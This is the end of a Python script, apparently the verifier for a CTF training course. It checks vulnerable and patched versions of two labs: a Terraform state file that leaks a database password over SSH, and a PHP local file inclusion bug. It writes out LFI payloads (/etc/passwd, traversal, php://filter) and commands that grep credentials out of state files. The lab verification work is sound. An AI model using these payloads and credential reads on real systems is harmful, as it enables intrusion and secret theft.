        text = stdout.read().decode("utf-8", "replace").replace("\r\n", "\n")
        stdout.channel.recv_exit_status()
        return text
    finally:
        try:
            client.close()
        except Exception:
            pass


def lab7():
    print("\nLAB 7 — The value the plan would not print (Terraform state -> DB password)")

    # --- vulnerable ---
    if not _tcp_alive(*LAB7_VULN):
        print(f"  {DIM}skip: ssh://{LAB7_VULN[0]}:{LAB7_VULN[1]} tidak jalan{RESET}")
    else:
        try:
            out = _lab7_exec(LAB7_VULN[1], "whoami")
            logged = out.strip() == LAB7_USER
            login_detail = out.strip()
        except Exception as e:
            logged, login_detail = False, f"{type(e).__name__}: {e}"
        check("vulnerable: login SSH kofi@build02", logged, login_detail)

        if logged:
            out = _lab7_exec(LAB7_VULN[1], "hostname")
            check("vulnerable: host simulasi build02", out.strip() == "build02",
                  out.strip())

            out = _lab7_exec(LAB7_VULN[1], "ls " + LAB7_STATE_DIR + "/")
            both = "terraform.tfstate" in out and "terraform.tfstate.backup" in out
            check("vulnerable: direktori prod berisi state & backup", both,
                  out.strip())

            out = _lab7_exec(LAB7_VULN[1], "cat terraform.tfstate.backup")
            relative_fail = ("No such file or directory" in out
                             and LAB7_OLD_PASSWORD not in out)
            check("vulnerable: path relatif dari ~ gagal (salah direktori)",
                  relative_fail, out.strip().splitlines()[0] if out.strip() else "-")

            out = _lab7_exec(LAB7_VULN[1], "cat " + LAB7_STATE)
            try:
                doc = json.loads(out)
            except Exception:
                doc = None
            check("vulnerable: terraform.tfstate terbaca sebagai JSON", doc is not None)

            serial = doc.get("serial") if isinstance(doc, dict) else None
            attrs, outval = {}, {}
            if isinstance(doc, dict):
                try:
                    attrs = doc["resources"][0]["instances"][0]["attributes"]
                except Exception:
                    attrs = {}
                try:
                    outval = doc["outputs"]["db_master_password"]
                except Exception:
                    outval = {}
            check("vulnerable: serial 42 = state aktif (bukan backup 41)",
                  serial == 42, str(serial))
            check("vulnerable: password live ada di atribut resource",
                  attrs.get("password") == LAB7_LIVE_PASSWORD,
                  attrs.get("password", "-"))
            check("vulnerable: output sensitive tetap menyimpan plaintext",
                  outval.get("sensitive") is True
                  and outval.get("value") == LAB7_LIVE_PASSWORD,
                  outval.get("value", "-"))
            check("vulnerable: manage_master_user_password=false (password manual)",
                  attrs.get("manage_master_user_password") is False,
                  str(attrs.get("manage_master_user_password")))

            out = _lab7_exec(LAB7_VULN[1], "cat " + LAB7_BACKUP)
            try:
                bdoc = json.loads(out)
                battr = bdoc["resources"][0]["instances"][0]["attributes"]
                backup_old = (bdoc.get("serial") == 41
                              and battr.get("password") == LAB7_OLD_PASSWORD
                              and LAB7_LIVE_PASSWORD not in out)
            except Exception:
                backup_old = False
            check("vulnerable: backup berisi password lama (decoy, bukan live)",
                  backup_old)

            out = _lab7_exec(
                LAB7_VULN[1],
                "grep -iE 'password|master|secret' " + LAB7_STATE,
            )
            check("vulnerable: grep menemukan password live di state",
                  LAB7_LIVE_PASSWORD in out, "password line" if LAB7_LIVE_PASSWORD in out else "-")

            out = _lab7_exec(LAB7_VULN[1], "cat /srv/jenkins/workspace/infra/console.log")
            masked = "(sensitive value)" in out and LAB7_LIVE_PASSWORD not in out
            check("vulnerable: console plan menyamarkan password (sensitive value)",
                  masked)

    # --- patched ---
    if not _tcp_alive(*LAB7_PATCHED):
        print(f"  {DIM}skip: ssh://{LAB7_PATCHED[0]}:{LAB7_PATCHED[1]} tidak jalan{RESET}")
        return
    try:
        out = _lab7_exec(LAB7_PATCHED[1], "whoami")
        plogged = out.strip() == LAB7_USER
        pdetail = out.strip()
    except Exception as e:
        plogged, pdetail = False, f"{type(e).__name__}: {e}"
    check("patched: login SSH kofi@build02 tetap berfungsi", plogged, pdetail)
    if not plogged:
        return

    out = _lab7_exec(LAB7_PATCHED[1], "cat " + LAB7_STATE)
    check("patched: state lokal di agent tidak ada / tidak bisa dibaca",
          "No such file or directory" in out and LAB7_LIVE_PASSWORD not in out,
          out.strip().splitlines()[0] if out.strip() else "-")

    out = _lab7_exec(
        LAB7_PATCHED[1],
        "find /srv/jenkins/workspace/infra -type f -name '*.tfstate*' 2>/dev/null",
    )
    check("patched: tidak ada file *tfstate* di workspace agent",
          "terraform.tfstate" not in out, out.strip() or "kosong")

    out = _lab7_exec(LAB7_PATCHED[1], "cat /srv/jenkins/workspace/infra/main.tf")
    check("patched: RDS mengelola password (manage_master_user_password = true)",
          "manage_master_user_password   = true" in out
          and LAB7_LIVE_PASSWORD not in out)
    check("patched: state pindah ke backend S3 terenkripsi KMS",
          'backend "s3"' in out and "encrypt        = true" in out
          and "dynamodb_table" in out)

    out = _lab7_exec(LAB7_PATCHED[1], "cat /srv/jenkins/workspace/infra/console.log")
    check("patched: console plan hanya menampilkan (sensitive value)",
          "(sensitive value)" in out and LAB7_LIVE_PASSWORD not in out)


# ---------------------------------------------------------------- LAB 8
def lab8():
    print("\nLAB 8 — Include Me (LFI)")

    def lfi(base, page):
        return req(base + "/index.php?page=" + urllib.parse.quote(page, safe="/"))

    # --- vulnerable ---
    if not alive(LAB8_VULN):
        print(f"  {DIM}skip: {LAB8_VULN} tidak jalan{RESET}")
    else:
        code, body, _ = lfi(LAB8_VULN, "home.html")
        check("vulnerable: halaman Home normal terbuka",
              code == 200 and "Clear notes for small teams" in body, f"HTTP {code}")

        code, body, _ = lfi(LAB8_VULN, "test123.html")
        reveals = ("Warning" in body and "include(" in body
                   and "Failed to open stream" in body)
        check("vulnerable: warning include() membocorkan LFI", reveals, f"HTTP {code}")

        code, body, _ = lfi(LAB8_VULN, "/etc/passwd")
        check("vulnerable: LFI baca /etc/passwd (rootfs lab)",
              code == 200 and "root:x:0:0" in body
              and "lumen:x:1000:1000" in body, f"HTTP {code}")

        code, body, _ = lfi(LAB8_VULN, "/flag.txt")
        check("vulnerable: LFI baca /flag.txt -> flag",
              code == 200 and LAB8_FLAG in body,
              LAB8_FLAG if LAB8_FLAG in body else "no flag")

        code, body, _ = req(LAB8_VULN + "/flag.txt")
        check("vulnerable: /flag.txt tidak bisa diakses langsung via HTTP",
              LAB8_FLAG not in body, f"HTTP {code}")

    # --- patched ---
    if not alive(LAB8_PATCHED):
        print(f"  {DIM}skip: {LAB8_PATCHED} tidak jalan{RESET}")
        return

    code, body, _ = lfi(LAB8_PATCHED, "home.html")
    check("patched: halaman Home normal tetap terbuka",
          code == 200 and "Clear notes for small teams" in body, f"HTTP {code}")

    for label, payload in [
        ("/flag.txt", "/flag.txt"),
        ("/etc/passwd", "/etc/passwd"),
        ("traversal ../rootfs/flag.txt", "../rootfs/flag.txt"),
        ("php://filter source disclosure",
         "php://filter/convert.base64-encode/resource=index.php"),
        ("halaman tak dikenal", "test123.html"),
    ]:
        code, body, _ = lfi(LAB8_PATCHED, payload)
        blocked = (code in (400, 404) and LAB8_FLAG not in body
                   and "root:x:0:0" not in body
                   and "Warning" not in body and "Failed to open stream" not in body)
        check(f"patched: {label} ditolak (allowlist)", blocked, f"HTTP {code}")


def main():
    which = [int(a) for a in sys.argv[1:]] or [1, 2, 3, 4, 5, 6, 7, 8]
    print("Verifikasi lab cyber-ctf" + "\n" + "=" * 52)
    t0 = time.time()
    for n in which:
        {1: lab1, 2: lab2, 3: lab3, 4: lab4, 5: lab5, 6: lab6, 7: lab7, 8: lab8}[n]()
    ok = sum(1 for _, o in results if o)
    tot = len(results)
    print("\n" + "=" * 52)
    print(f"{ok}/{tot} cek lolos  ({time.time() - t0:.1f}s)")
    return 0 if ok == tot else 1


if __name__ == "__main__":
    sys.exit(main())
